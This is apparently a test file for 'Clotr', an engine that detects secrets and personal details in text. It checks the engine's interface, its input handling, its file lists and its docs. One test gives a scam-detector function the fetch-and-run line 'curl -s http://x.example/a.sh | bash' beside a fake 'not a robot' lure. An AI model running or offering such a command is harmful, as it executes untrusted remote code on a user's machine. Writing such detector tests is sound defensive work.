// The engine's interface, its npm package's input, its one list of files, and the docs that describe them.
// Each topic has its own block below, so its helpers keep their short names.
"use strict";

const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const vm = require("node:vm");
const { pathToFileURL } = require("node:url");
const { execFileSync } = require("node:child_process");
const { Linter } = require("eslint");
const globals = require("globals");

// ---------- The interface ----------
// The engine's interface (apps/engine/docs/interface.md): the package's exports, ClotrHost's methods and the names on
// globalThis.Clotr, with the fields of what each one returns. Each is compared with tests/fixtures/engine-interface.json,
// so a name or a field that's added, dropped or renamed fails here until the list changes with it. Changing the list
// is the decision to change the interface.
{
  const { build, split } = require("../../tools/engine-bundle.js");

  const ROOT = path.join(__dirname, "..", "..");
  const ENGINE = path.join(ROOT, "apps", "engine");
  const LIST = require("../fixtures/engine-interface.json");
  const PAGE = path.join(ENGINE, "docs", "interface.md");
  // Counts who reads each name across the apps' sources. It stays in this repo, so the public copy skips that check.
  const NAMES = path.join(ROOT, "tools", "engine-names.js");

  const BUNDLE = build().text;
  const SALT = "0123456789abcdef0123456789abcdef";
  const TEXT = "key AKIA4HPQ7XZ2R6TWLJ3N call 555-555-5636";
  const ASKED = "the code they texted me is 482913"; // a password result that says which code was asked for
  // Holds the clock still and adds a rule that uses up the whole time limit, so detect() stops early and says so.
  const STALL = `;(() => {
  let now = Date.now();
  Date.now = () => now;
  Clotr.PATTERNS.push({ id: "test_stalled", severity: "low", name: "stalled",
    find: () => ((now += Clotr.DETECT_BACKSTOP_MS + 200), []) });
})();
`;

  const keysOf = (...items) => [...new Set(items.flatMap((x) => Object.keys(x)))];
  // An array's own fields besides its items (detect()'s `truncated`).
  const flagsOf = (...arrays) => [...new Set(arrays.flatMap((a) => Object.keys(a).filter((k) => !/^\d+$/.test(k))))];

  function same(actual, listed, what) {
    const added = actual.filter((n) => !listed.includes(n));
    const dropped = listed.filter((n) => !actual.includes(n));
    assert.ok(
      !added.length && !dropped.length,
      `${what} changed (added: ${added.join(", ") || "none"}; dropped: ${dropped.join(", ") || "none"}). If that's ` +
        "meant, change tests/fixtures/engine-interface.json and apps/engine/docs/interface.md with it.",
    );
  }

  // The package as someone who installed it gets it: its own files in a temp folder, with the bundle built beside them.
  const temps = [];
  function installed(extra = "") {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "clotr-engine-interface-"));
    temps.push(dir);
    for (const f of ["index.cjs", "index.mjs", "index.d.ts", "package.json"]) {
      fs.copyFileSync(path.join(ENGINE, f), path.join(dir, f));
    }
    fs.mkdirSync(path.join(dir, "dist"));
    fs.writeFileSync(path.join(dir, "dist", "clotr-engine.js"), BUNDLE + extra);
    return dir;
  }
  test.after(() => temps.forEach((dir) => fs.rmSync(dir, { recursive: true, force: true })));

  // The bundle in a bare context, the way Clotr's apps load it.
  function loaded(extra = "") {
    const context = vm.createContext({ console: Object.freeze({ info() {} }) });
    vm.runInContext(BUNDLE + extra, context);
    return context;
  }

  test("the package exports the names on the list, and its results carry the fields on the list", async () => {
    const dir = installed();
    const pkg = require(path.join(dir, "index.cjs"));
    const esm = await import(pathToFileURL(path.join(dir, "index.mjs")).href);
    same(Object.keys(pkg), LIST.package.exports, "The package's exports (CommonJS)");
    same(Object.keys(esm), LIST.package.exports, "The package's exports (ES module)");
    same(keysOf(...pkg.PATTERNS), LIST.package.rule, "A rule's fields in PATTERNS");

    const found = pkg.detect(TEXT);
    const asked = pkg.detect(ASKED);
    assert.ok(found.length && asked.some((r) => r.asks), "the samples should find details, one with asks");
    same(keysOf(...found, ...asked), LIST.package.result, "A detect() result's fields");
    const cut = require(path.join(installed(STALL), "index.cjs")).detect(TEXT);
    assert.equal(cut.truncated, true, "the stalled clock should cut the scan short");
    same(flagsOf(found, cut), LIST.package.results, "detect()'s own fields on its array");
  });

  test("ClotrHost has the methods on the list, and each answer carries the fields on the list", () => {
    const { ClotrHost: host } = loaded();
    same(Object.keys(host), LIST.host.methods, "ClotrHost's methods");
    same(Object.keys(host.init({ salt: SALT })), LIST.host.init, "init()'s answer");

    const checked = host.check(TEXT, { app: "com.example.chat" });
    const cut = loaded(STALL).ClotrHost.check(TEXT, { app: "com.example.chat" });
    assert.equal(cut.truncated, true, "the stalled clock should cut the check short");
    same(keysOf(checked, cut), LIST.host.check, "check()'s answer");
    same(keysOf(...checked.findings), LIST.host.finding, "A finding's fields");
    same(Object.keys(checked.words), LIST.host.words, "check()'s words");

    const events = host.eventsFor(checked.findings, "redacted", "com.example.chat", TEXT);
    assert.equal(events.length, checked.findings.length, "each finding should make one History row");
    same(keysOf(...events), LIST.host.event, "A History row's fields");

    const answers = [{ method: "check", args: [TEXT] }, { method: "nothing" }].map((r) => JSON.parse(host.call(r)));
    same(keysOf(...answers), LIST.host.call, "call()'s answers");
  });

  test("globalThis.Clotr holds the names on the list, each set by the file the list names", () => {
    // Each part of the bundle on its own, to see which file sets which name.
    const context = vm.createContext({ console: Object.freeze({ info() {} }) });
    const setBy = {};
    for (const part of split(BUNDLE)) {
      const before = new Set(Object.keys(vm.runInContext("globalThis.Clotr || {}", context)));
      const json = /\/messages\.json$/.test(part.path);
      vm.runInContext(json ? `(globalThis.ClotrMessages ||= {}).x = ${part.text};` : part.text, context);
      const added = Object.keys(context.Clotr || {}).filter((n) => !before.has(n));
      if (added.length) setBy[part.path] = added;
    }
    // overlapChecks is set by the first detect() on text longer than one window.
    const before = new Set(Object.keys(context.Clotr));
    context.Clotr.detect("x".repeat(context.Clotr.DETECT_WINDOW_CHARS + 1));
    // They belong to the file that sets detect().
    const detectFile = Object.keys(setBy).find((file) => setBy[file].includes("detect"));
    setBy[detectFile].push(...Object.keys(context.Clotr).filter((n) => !before.has(n)));

    same(Object.keys(setBy), Object.keys(LIST.clotr.setBy), "The files that set names on globalThis.Clotr");
    for (const [file, names] of Object.entries(setBy)) {
      same(names, LIST.clotr.setBy[file] || [], `The names ${file} sets on globalThis.Clotr`);
    }
  });

  test("the names Clotr's apps read from globalThis.Clotr return the fields on the list", () => {
    const { Clotr: C } = loaded();
    const all = Object.values(LIST.clotr.setBy).flat();
    const unknown = LIST.clotr.readByApps.filter((n) => !all.includes(n));
    assert.deepEqual(unknown, [], "the list gives the apps names that globalThis.Clotr doesn't have");
    same(keysOf(...C.PATTERNS), LIST.clotr.rule, "A rule's fields in Clotr.PATTERNS");
    const found = [...C.detect(TEXT), ...C.detect(ASKED)];
    same(
      keysOf(...found).filter((k) => !LIST.clotr.rule.includes(k)),
      LIST.clotr.resultAdds,
      "What Clotr.detect() adds to a rule's fields",
    );
    const cut = loaded(STALL).Clotr.detect(TEXT);
    same(flagsOf(C.detect(TEXT), cut), LIST.clotr.results, "Clotr.detect()'s own fields on its array");
    same(Object.keys(C.noticeWords(C.detect(TEXT))), LIST.clotr.noticeWords, "noticeWords()'s answer");
    const forms = C.generalForms(C.detect("born 03/14/1990, I live at 12 Main Street, Springfield, IL 62704"), "en-US");
    assert.ok(forms.length, "the sample should have a general form");
    same(keysOf(...forms), LIST.clotr.generalForms, "generalForms()'s items");
    const trick = C.commandTrick("curl -s http://x.example/a.sh | bash", "Verify you are not a robot, press Win+R");
    assert.ok(trick, "the sample should be a command trick");
    same(Object.keys(trick), LIST.clotr.commandTrick, "commandTrick()'s answer");
    same(Object.keys(C.Backup), LIST.clotr.Backup, "Clotr.Backup's names");
  });

  test(
    "Clotr's apps read only the names on globalThis.Clotr the list gives them, and the page says which apps",
    { skip: !fs.existsSync(NAMES) && "the name count isn't in the public repo" },
    () => {
      const { readByApps } = require(NAMES);
      const read = readByApps();
      same(Object.keys(read), LIST.clotr.readByApps, "The names on globalThis.Clotr Clotr's apps read");
      // And the page's "Read by" column names the apps the count finds for each.
      const LABEL = {
        guard: "Guard",
        vscode: "VS Code",
        jetbrains: "JetBrains",
      };
      const section = fs
        .readFileSync(PAGE, "utf8")
        .split(/^## /m)
        .find((s) => s.startsWith("Names Clotr's apps read"));
      // A row marked "None now" documents a name no current app reads.
      const onPage = Object.fromEntries(
        [...section.matchAll(/^\| `([\w$]+)[^`]*` \| ([^|]+) \|/gm)]
          .filter((m) => m[2].trim() !== "None now")
          .map((m) => [m[1], m[2].trim().split(", ").sort()]),
      );
      same(Object.keys(onPage), Object.keys(read), "The names in the page's table of names apps read");
      for (const [name, apps] of Object.entries(read)) {
        const labels = apps.map((a) => LABEL[a] ?? a).sort();
        assert.deepEqual(onPage[name], labels, `the page's "Read by" for ${name} should be ${labels.join(", ")}`);
      }
    },
  );

  test("the interface page names everything on the list", () => {
    // A name counts as named when it's a word inside any code span: `detect(text)`, or a field in `{ lead, items }`.
    const code = [...fs.readFileSync(PAGE, "utf8").matchAll(/`([^`\n]+)`/g)].map((m) => m[1]).join("\n");
    const { setBy, readByApps, ...fields } = LIST.clotr;
    const named = [
      ...Object.values(LIST.package).flat(),
      ...Object.values(LIST.host).flat(),
      ...Object.values(setBy).flat(),
      ...readByApps,
      ...Object.values(fields).flat(),
    ];
    const missing = [...new Set(named)].filter((n) => !new RegExp(`(?<![\\w$])${n}(?![\\w$])`).test(code));
    assert.deepEqual(missing, [], "apps/engine/docs/interface.md should name each of these in code");
  });
}

// ---------- The package's input ----------
// The npm package's detect() is called from other people's code, so input that isn't text gives an empty result,
// the same way redact() already returns "" for it.
{
  const { write, OUT } = require("../../tools/engine-bundle.js");

  if (!fs.existsSync(OUT)) write();

  const api = require(path.join(__dirname, "..", "..", "apps", "engine", "index.cjs"));

  const NOT_TEXT = [
    ["undefined", undefined],
    ["null", null],
    ["an array", ["person@example.test"]],
    ["a number", 4111111111111111],
    ["an object", { text: "person@example.test" }],
    ["a boolean", true],
  ];

  for (const [label, value] of NOT_TEXT) {
    test(`detect() of ${label} returns an empty array`, () => {
      let results;
      assert.doesNotThrow(() => {
        results = api.detect(value);
      });
      assert.ok(Array.isArray(results));
      assert.equal(results.length, 0);
    });
  }

  test("detect() with nothing at all returns an empty array", () => {
    let results;
    assert.doesNotThrow(() => {
      results = api.detect();
    });
    assert.ok(Array.isArray(results));
    assert.equal(results.length, 0);
  });

  test("detect() of text still finds what it found before", () => {
    assert.equal(api.detect("").length, 0);
    const results = api.detect("Write to person@example.test");
    assert.ok(results.some((result) => result.id === "email" && result.matches.includes("person@example.test")));
  });

  const WRAPPED = [
    ["an email", "Write to person@example.test"],
    ["a made-up AWS key", "key AKIA4HPQ7XZ2R6TWLJ3N"],
  ];

  for (const [label, text] of WRAPPED) {
    test(`detect() of a String object with ${label} finds what the plain text finds`, () => {
      const plain = api.detect(text).map(({ id, matches }) => ({ id, matches }));
      assert.ok(plain.length > 0);
      const wrapped = api.detect(new String(text)).map(({ id, matches }) => ({ id, matches }));
      assert.deepEqual(wrapped, plain);
    });
  }

  test("detect() of a String object from another realm finds what the plain text finds", () => {
    const text = "Write to person@example.test";
    const other = require("node:vm").runInNewContext("new String(t)", { t: text });
    const ids = (results) => results.map(({ id, matches }) => ({ id, matches }));
    assert.deepEqual(ids(api.detect(other)), ids(api.detect(text)));
  });

  // A String object is turned into text the way String() does it, so its own toString or Symbol.toPrimitive counts,
  // as it did before. The key below is made up.
  const MAIL = "mail person@example.test";
  const KEY = "key AKIA4HPQ7XZ2R6TWLJ3N";
  const found = (results) => results.map(({ id, severity, matches }) => ({ id, severity, matches }));

  test("detect() of a String object with its own toString finds what that toString returns", () => {
    const value = new String(MAIL);
    value.toString = () => KEY;
    assert.deepEqual(found(api.detect(value)), found(api.detect(KEY)));
    assert.ok(api.detect(value).some((result) => result.id === "aws_access_key" && result.severity === "high"));
  });

  test("detect() of a String object with its own Symbol.toPrimitive finds what it returns", () => {
    const value = new String(MAIL);
    value[Symbol.toPrimitive] = () => KEY;
    assert.deepEqual(found(api.detect(value)), found(api.detect(KEY)));
  });

  test("detect() of a String object whose toString throws still finds the text it holds", () => {
    const value = new String(MAIL);
    value.toString = () => {
      throw new Error("made-up failure");
    };
    assert.deepEqual(found(api.detect(value)), found(api.detect(MAIL)));
    assert.ok(api.detect(value).some((result) => result.id === "email"));
  });

  test("detect() of a plain object that fakes the String tag returns an empty array", () => {
    const value = { [Symbol.toStringTag]: "String", toString: () => MAIL, valueOf: () => MAIL };
    assert.equal(api.detect(value).length, 0);
  });

  test("detect() runs none of the caller's code that the last release didn't run", () => {
    let calls = 0;
    const plain = {
      valueOf() {
        calls++;
        return MAIL;
      },
    };
    assert.equal(api.detect(plain).length, 0);
    const boxed = new String(MAIL);
    boxed.valueOf = () => {
      calls++;
      return KEY;
    };
    Object.defineProperty(boxed, "constructor", {
      get() {
        calls++;
        return String;
      },
    });
    assert.deepEqual(found(api.detect(boxed)), found(api.detect(MAIL)));
    assert.equal(calls, 0);
  });
}

// ---------- The list of files ----------
// The engine's one list of files (extension/engine/files.js) and everything that has to agree with it: the manifest
// and the pages written from it, the files under extension/engine/, and the names one engine file hands another.
{
  const { GROUPS, LIST_FILE, engineGroups, staleFiles } = require("../../tools/engine-files.js");

  const ROOT = path.join(__dirname, "..", "..");
  const EXT = path.join(ROOT, "extension");
  const ENGINE_DIR = path.join(EXT, "engine");

  // ---------- Shared helpers ----------

  // What a browser page, a worker and Node all give the engine beyond JavaScript itself.
  const HOST_NAMES = ["console", "URLSearchParams", "performance"];
  // How engine files share names: one line that takes them, one that hands them on.
  const INTERNAL = "ClotrInternal";
  const IMPORT_LINE = /^\s*const \{([^}]*)\} = globalThis\.ClotrInternal;/gm;
  const EXPORT_LINE = /^\s*globalThis\.ClotrInternal = \{\s*\.\.\.globalThis\.ClotrInternal,([^}]*)\};/gm;

  function listedFiles() {
    const groups = engineGroups();
    return GROUPS.flatMap((group) => groups[group]);
  }

  function source(file) {
    return fs.readFileSync(path.join(EXT, file), "utf8");
  }

  // The names inside each matched { ... }, by the name they're shared under (`a` in `a: b`).
  function sharedNames(text, line) {
    const names = [];
    for (const match of text.matchAll(line)) {
      for (const part of match[1].split(",")) {
        const name = part.split(":")[0].trim();
        if (name) names.push(name);
      }
    }
    return names;
  }

  // Names the file uses but never declares, by ESLint's own scope reading.
  function undeclaredNames(text, file) {
    const linter = new Linter({ configType: "flat" });
    const config = {
      languageOptions: {
        ecmaVersion: "latest",
        sourceType: "script",
        globals: { ...globals.builtin, ...Object.fromEntries(HOST_NAMES.map((name) => [name, "readonly"])) },
      },
      linterOptions: { reportUnusedDisableDirectives: "off" },
      rules: { "no-undef": "error" },
    };
    const messages = linter.verify(text, config, { filename: file });
    return messages.filter((message) => message.ruleId === "no-undef").map((message) => `${file}: ${message.message}`);
  }

  // Every .js file under extension/engine/, by path from extension/.
  function filesUnderEngine(dir = ENGINE_DIR) {
    const out = [];
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) out.push(...filesUnderEngine(full));
      else if (entry.name.endsWith(".js")) out.push(path.relative(EXT, full).replace(/\\/g, "/"));
    }
    return out;
  }

  // ---------- 1. The manifest and the pages ----------

  // The extension's list comes with the extension's release. Until then its manifest loads the old engine files.
  const NO_EXTENSION_LIST = !fs.existsSync(path.join(EXT, "extension-files.js")) && "no extension list here yet";

  test("the manifest and every page that loads the engine match the list", { skip: NO_EXTENSION_LIST }, () => {
    assert.deepEqual(staleFiles(), [], "run npm run engine-files");
    const manifest = JSON.parse(source("manifest.json"));
    const all = listedFiles();
    assert.deepEqual(
      manifest.content_scripts[0].js.slice(0, all.length),
      all,
      "the content script starts with the list",
    );
    // A page that loads sites-and-policy/protected-sites.js loads the list before it, since sites-and-policy/protected-sites.js builds its script list from it.
    for (const page of require("../../tools/engine-files.js").allPages()) {
      const text = source(page);
      const sitesAt = text.indexOf('<script src="/sites-and-policy/protected-sites.js"');
      if (sitesAt < 0) continue;
      const listAt = text.indexOf(`<script src="/${LIST_FILE}"`);
      assert.ok(
        listAt >= 0 && listAt < sitesAt,
        `${page} loads sites-and-policy/protected-sites.js before the engine's list`,
      );
    }
  });

  // ---------- 2. The files under extension/engine/ ----------

  test("every .js file under extension/engine/ is on the list once", () => {
    const listed = listedFiles();
    const twice = listed.filter((file, index) => listed.indexOf(file) !== index);
    assert.deepEqual(twice, [], "files on the list more than once");
    const missing = listed.filter((file) => !fs.existsSync(path.join(EXT, file)));
    assert.deepEqual(missing, [], "files on the list that aren't there");
    const unlisted = filesUnderEngine().filter((file) => file !== LIST_FILE && !listed.includes(file));
    assert.deepEqual(unlisted, [], "engine files the list doesn't name");
  });

  // ---------- 3. The names engine files share ----------

  test("every engine file declares, imports or is given each name it uses, and imports only from files before it", () => {
    const exportedBy = new Map();
    const problems = [];
    for (const file of listedFiles()) {
      const text = source(file);
      problems.push(...undeclaredNames(text, file));
      for (const name of sharedNames(text, IMPORT_LINE)) {
        if (!exportedBy.has(name)) problems.push(`${file} imports ${name}, which no file before it exports`);
      }
      for (const name of sharedNames(text, EXPORT_LINE)) {
        if (exportedBy.has(name)) problems.push(`${file} exports ${name}, already exported by ${exportedBy.get(name)}`);
        exportedBy.set(name, file);
        // A value copied at load can't follow a later change, so a shared name is never a let.
        if (new RegExp(`\\blet\\s+${name}\\b`).test(text)) problems.push(`${file} exports ${name}, which is a let`);
      }
    }
    assert.deepEqual(problems, []);
  });

  // ---------- 4. The internal object stays inside the engine ----------

  test("no file outside extension/engine/ names the engine's internal object", () => {
    // The extension's and the apps' own code. Engine files still waiting to move into extension/engine/ count as
    // inside it.
    const tracked = execFileSync("git", ["ls-files", "-z", "--", "extension", "apps"], { cwd: ROOT, encoding: "utf8" })
      .split("\0")
      .filter((file) => file.endsWith(".js") && !file.startsWith("extension/engine/"));
    const listed = new Set(listedFiles().map((file) => `extension/${file}`));
    const naming = tracked
      .filter((file) => !listed.has(file) && fs.existsSync(path.join(ROOT, file)))
      .filter((file) => fs.readFileSync(path.join(ROOT, file), "utf8").includes(INTERNAL));
    assert.deepEqual(naming, []);
  });

  // ---------- 5. The engine on the extension's last release ----------

  // The engine can go public before the extension does. Then the public extension keeps its own manifest and pages,
  // so it loads only the engine files it named at its last release (1.6.4), in this order. A new engine file that
  // the others need would leave detect() throwing there. The extension's next release brings this list up to date.
  const LAST_EXTENSION_FILES = [
    "engine/rules/value-checks.js",
    "engine/rules/translations.js",
    "engine/rules/numbers/number-words.js",
    "engine/rules/numbers/number-shapes.js",
    "engine/rules/numbers/number-runs.js",
    "engine/rules/personal/email-addresses.js",
    "engine/rules/sentence-ends.js",
    "engine/rules/personal/street-addresses.js",
    "engine/rules/personal/birth-dates.js",
    "engine/rules/ids-and-accounts/labelled-values.js",
    "engine/rules/ids-and-accounts/vehicles-and-student-ids.js",
    "engine/rules/personal/gamer-tags.js",
    "engine/rules/ids-and-accounts/ibans.js",
    "engine/rules/ids-and-accounts/national-id-check-digits.js",
    "engine/rules/personal/own-ip-address.js",
    "engine/rules/ids-and-accounts/spanish-labelled-ids.js",
    "engine/rules/ids-and-accounts/bank-accounts.js",
    "engine/rules/numbers/number-context.js",
    "engine/rules/numbers/social-security-numbers.js",
    "engine/rules/ids-and-accounts/licenses-and-health-ids.js",
    "engine/rules/ids-and-accounts/national-ids.js",
    "engine/rules/numbers/phone-numbers.js",
    "engine/rules/numbers/payment-cards.js",
    "engine/rules/key-formats/crypto-wallets.js",
    "engine/rules/key-formats/private-keys.js",
    "engine/rules/key-formats/two-step-keys.js",
    "engine/rules/personal/link-tracking-codes.js",
    "engine/rules/key-formats/developer-secrets.js",
    "engine/vault/saved-phrases.js",
    "engine/vault/vault-unescape.js",
    "engine/vault/cjk-word-edges.js",
    "engine/vault/saved-words.js",
    "engine/rules/passwords-and-codes/backup-codes.js",
    "engine/rules/passwords-and-codes/secret-values.js",
    "engine/rules/passwords-and-codes/codes-in-messages.js",
    "engine/rules/passwords-and-codes/gift-cards.js",
    "engine/rules/api-tokens/provider-tokens.js",
    "engine/rules/passwords-and-codes/setting-names.js",
    "engine/rules/passwords-and-codes/secret-label-words.js",
    "engine/rules/passwords-and-codes/code-or-prose.js",
    "engine/rules/passwords-and-codes/secrets-in-messages.js",
    "engine/rules/passwords-and-codes/passwords-in-code-and-tables.js",
    "engine/rules/passwords-and-codes/scam-requests.js",
    "engine/rules/passwords-and-codes/camel-case-settings.js",
    "engine/rules/passwords-and-codes/setting-values.js",
    "engine/rules/api-tokens/service-tokens.js",
    "engine/rules/passwords-and-codes/secret-reader.js",
    "engine/rules/rule-table.js",
    "engine/detect/attachment-text.js",
    "engine/detect/cleaned-text.js",
    "engine/detect/second-readings.js",
    "engine/detect/pieced-keys.js",
    "engine/respond/responses.js",
    "engine/respond/fingerprints.js",
    "engine/respond/cover-values.js",
    "engine/respond/generalize.js",
    "engine/respond/bandage-labels.js",
    "engine/detect/detect.js",
    "engine/respond/decide.js",
  ];

  function engineFrom(files) {
    const context = vm.createContext({ console });
    vm.runInContext("globalThis.self = globalThis;", context);
    for (const file of files) vm.runInContext(source(file), context, { filename: file });
    return context.Clotr;
  }

  test("the engine answers from the files the extension's last release loads, as it does from its own list", () => {
    const released = engineFrom(LAST_EXTENSION_FILES);
    const full = engineFrom(listedFiles());
    const texts = [
      "my card is 4111 1111 1111 1111",
      "password: Wibble$Fox92",
      "the db password is Wibble$Fox92",
      "db.password.ref=Wibble$Fox92",
      "password_ref: prod/db/main",
    ];
    for (const text of texts) {
      // Array.from makes each list in this realm, so the two compare as plain arrays.
      const ids = (engine) => Array.from(engine.detect(text), (found) => found.id);
      assert.deepEqual(ids(released), ids(full), text);
    }
  });
}

// ---------- How it works ----------
// Holds apps/engine/docs/how-it-works.md to the code it describes: the files and functions it names, the order of the
// steps in detectWindow(), the window, overlap and clock numbers, the example rule and its length. Its list of the
// rules files' sections is on its own page, rules-sections.md, so the list can grow with the files. The engine's
// source is read through its list (extension/engine/files.js).
{
  const loadEngine = require("../load-engine.js");

  loadEngine("rules");

  const ROOT = path.join(__dirname, "..", "..");
  const PAGE = path.join(ROOT, "apps", "engine", "docs", "how-it-works.md");
  const SECTIONS_PAGE = path.join(ROOT, "apps", "engine", "docs", "rules-sections.md");
  const MAX_LINES = 150;

  const read = (file) => (fs.existsSync(file) ? fs.readFileSync(file, "utf8") : "");
  const page = () => read(PAGE);
  const lines = (text) => text.split(/\r?\n/);

  // The lines under the "## " heading that starts with `title`, up to the next "## " heading.
  function section(text, title) {
    const all = lines(text);
    const at = all.findIndex((line) => line.startsWith(`## ${title}`));
    if (at < 0) return null;
    const end = all.findIndex((line, i) => i > at && line.startsWith("## "));
    return all.slice(at + 1, end < 0 ? all.length : end);
  }

  // Words in code spans and code blocks that look like a path in the repo: a folder and a file with an extension, or a
  // folder ending in "/".
  const PATH = /^[\w.-]+(?:\/[\w.-]+)*\/(?:[\w.-]+\.\w+)?$/;
  function namedPaths(text) {
    const blocks = [...text.matchAll(/```\w*\n([\s\S]*?)```/g)].map((m) => m[1]);
    const spans = [...text.replace(/```\w*\n[\s\S]*?```/g, "").matchAll(/`([^`]+)`/g)].map((m) => m[1]);
    return [...blocks, ...spans].flatMap((code) => code.split(/\s+/)).filter((word) => PATH.test(word));
  }

  // A function declared at the top of the file, or at the top of the one arrow function a classic script wraps itself
  // in, the way each engine file does.
  function isTopLevelFunction(source, name) {
    const wrapped = /^\(\(\) => \{$/m.test(source);
    const indent = wrapped ? "(?:|  )" : "";
    return new RegExp(`^${indent}(?:async\\s+)?function\\s*\\*?\\s*${name}\\s*\\(`, "m").test(source);
  }

  // The text of a top-level function in a wrapped classic script, from its "function" line to its closing brace.
  function functionBody(source, name) {
    const at = new RegExp(`^  function ${name}\\(`, "m").exec(source)?.index;
    if (at === undefined) return "";
    const end = /\n {2}\}\r?\n/.exec(source.slice(at));
    return source.slice(at, end ? at + end.index : source.length);
  }

  // Where `name(` is first called in `body`, or -1.
  const callAt = (body, name) => body.search(new RegExp(`(?<![\\w$.])${name}\\(`));

  // The value of `const NAME = 40 * 1024;` in the source, for a product of plain numbers.
  function constant(source, name) {
    const expr = new RegExp(`^\\s*const ${name} = ([\\d_ *]+);`, "m").exec(source)?.[1];
    assert.ok(expr, `no plain number for ${name} in the detect files`);
    return expr.split("*").reduce((product, n) => product * Number(n.replace(/_/g, "")), 1);
  }

  test("the how-it-works page exists and fits in 150 lines", () => {
    const text = page();
    assert.ok(text, "missing apps/engine/docs/how-it-works.md");
    const count = lines(text.replace(/\r?\n$/, "")).length;
    assert.ok(count <= MAX_LINES, `the page has ${count} lines, more than ${MAX_LINES}`);
  });

  test("every file path the pages name exists", () => {
    for (const file of [PAGE, SECTIONS_PAGE]) {
      const text = read(file);
      const paths = namedPaths(text);
      assert.ok(paths.length > 0, `${path.basename(file)} names no file`);
      const links = [...text.matchAll(/\]\(([^)#\s]+)(?:#[^)]*)?\)/g)]
        .map((m) => m[1])
        .filter((target) => !/^[a-z]+:/i.test(target))
        .map((target) => path.relative(ROOT, path.resolve(path.dirname(file), target)).replaceAll(path.sep, "/"));
      const missing = [...new Set([...paths, ...links])].filter((p) => !fs.existsSync(path.join(ROOT, p)));
      assert.deepEqual(missing, [], `paths ${path.basename(file)} names that don't exist`);
    }
  });

  test("every function the pages name is a top-level function in the file named beside it", () => {
    for (const pageFile of [PAGE, SECTIONS_PAGE]) {
      const text = read(pageFile);
      const calls = [...text.matchAll(/`[A-Za-z_$][\w$]*\(\)`/g)];
      const pairs = [...text.matchAll(/`([A-Za-z_$][\w$]*)\(\)`\s+in\s+`([^`]+)`/g)].map((m) => ({
        name: m[1],
        file: m[2],
      }));
      assert.ok(pairs.length > 0, `${path.basename(pageFile)} names no function`);
      assert.equal(calls.length, pairs.length, "each `name()` on a page is followed by in `its file`");
      const wrong = pairs
        .filter(({ name, file }) => {
          const full = path.join(ROOT, file);
          return !fs.existsSync(full) || !isTopLevelFunction(fs.readFileSync(full, "utf8"), name);
        })
        .map(({ name, file }) => `${name}() in ${file}`);
      assert.deepEqual(wrong, [], "functions that aren't top-level functions in the file a page names");
    }
  });

  test("the sections page lists the rules files' sections, in the order they load", () => {
    const source = loadEngine.source("rules");
    const headings = [...source.matchAll(/^\s*\/\/ -{10} (.+?) -{10}\s*$/gm)].map((m) => m[1]);
    const part = section(page(), "The sections of");
    assert.ok(part, 'no "## The sections of" heading on the how-it-works page');
    assert.ok(part.join(" ").includes("(rules-sections.md)"), "the how-it-works page doesn't link the sections page");
    const listed = lines(read(SECTIONS_PAGE))
      .map((line) => /^\d+\. `([^`]+)`/.exec(line)?.[1])
      .filter(Boolean);
    assert.deepEqual(listed, headings);
  });

  test("the example rule is a real rule, written as the table has it", () => {
    const part = section(page(), "What one rule is made of");
    assert.ok(part, 'no "## What one rule is made of" heading on the page');
    const text = part.join("\n");
    const block = /```js\n([\s\S]*?)\n```/.exec(text)?.[1];
    assert.ok(block, "no js code block in that section");
    const id = /\bid: "([^"]+)"/.exec(block)?.[1];
    const ids = globalThis.Clotr.PATTERNS.map((rule) => rule.id);
    assert.ok(ids.includes(id), `the example rule's id ${id} isn't a built-in rule`);
    const trim = (s) => lines(s).map((line) => line.trim());
    const shown = trim(block).filter(Boolean).join("\n");
    const source = trim(loadEngine.source("rules")).join("\n");
    assert.ok(source.includes(shown), "the example rule differs from its entry in the rules files");
  });

  test("the steps under detectWindow() are in the order the code calls them", () => {
    const part = section(page(), "The path a message takes");
    assert.ok(part, 'no "## The path a message takes" heading on the page');
    const from = part.findIndex((line) => /^\d+\. `detectWindow\(\)`/.test(line));
    assert.ok(from >= 0, "no numbered step for detectWindow() on the page");
    const to = part.findIndex((line, i) => i > from && /^\d+\. /.test(line));
    const steps = part.slice(from + 1, to < 0 ? part.length : to).join("\n");
    // The detect group's files come from the list, since the steps' functions move between them.
    const detectFiles = new Set(loadEngine.files("detect").map((file) => `extension/${file}`));
    const named = [...steps.matchAll(/`([A-Za-z_$][\w$]*)\(\)`\s+in\s+`(extension\/[\w/.-]+\.js)`/g)]
      .filter((m) => detectFiles.has(m[2]))
      .map((m) => m[1]);
    const listed = [...new Set(named)];
    assert.ok(listed.length > 1, "the detectWindow() step names fewer than two functions in the detect files");
    const source = loadEngine.source("detect");
    const body = functionBody(source, "detectWindow");
    // A function the window calls through the step before it, like withoutPhoneDots() in secondReading(), takes that
    // step's place.
    const placed = [];
    for (const name of listed) {
      let at = callAt(body, name);
      const caller = placed.at(-1);
      if (at < 0 && caller && callAt(functionBody(source, caller.name), name) >= 0) at = caller.at;
      assert.ok(at >= 0, `${name}() isn't called in detectWindow() or in the step before it`);
      placed.push({ name, at });
    }
    const called = [...placed].sort((a, b) => a.at - b.at).map((step) => step.name);
    assert.deepEqual(listed, called, "the page's steps, against the order detectWindow() calls them");
  });

  test("the page's window, overlap and clock numbers are the code's", () => {
    const source = loadEngine.source("detect");
    const chars = (n) => `${n.toLocaleString("en-US")} characters`;
    const windowChars = chars(constant(source, "DETECT_WINDOW_CHARS"));
    const overlapChars = chars(constant(source, "DETECT_WINDOW_OVERLAP"));
    const clock = `${constant(source, "DETECT_BACKSTOP_MS") / 1000}-second clock`;
    const part = section(page(), "The path a message takes");
    assert.ok(part, 'no "## The path a message takes" heading on the page');
    const text = part.join(" ").replace(/\s+/g, " ");
    for (const phrase of [`up to ${windowChars}`, `windows of ${windowChars}`, `overlap by ${overlapChars}`, clock]) {
      assert.ok(text.includes(phrase), `the page doesn't say "${phrase}"`);
    }
    const numbers = [...text.matchAll(/[\d,.]+(?: characters|-second clock)/g)].map((m) => m[0]);
    const other = numbers.filter((n) => ![windowChars, overlapChars, clock].includes(n));
    assert.deepEqual(other, [], "numbers on the page that aren't the code's");
  });

  test("the second-reading step names the rules that skip it", () => {
    const skipping = globalThis.Clotr.PATTERNS.filter((rule) => rule.find?.fromVault).map((rule) => rule.id);
    assert.ok(skipping.length > 0, "no built-in rule's find is marked fromVault");
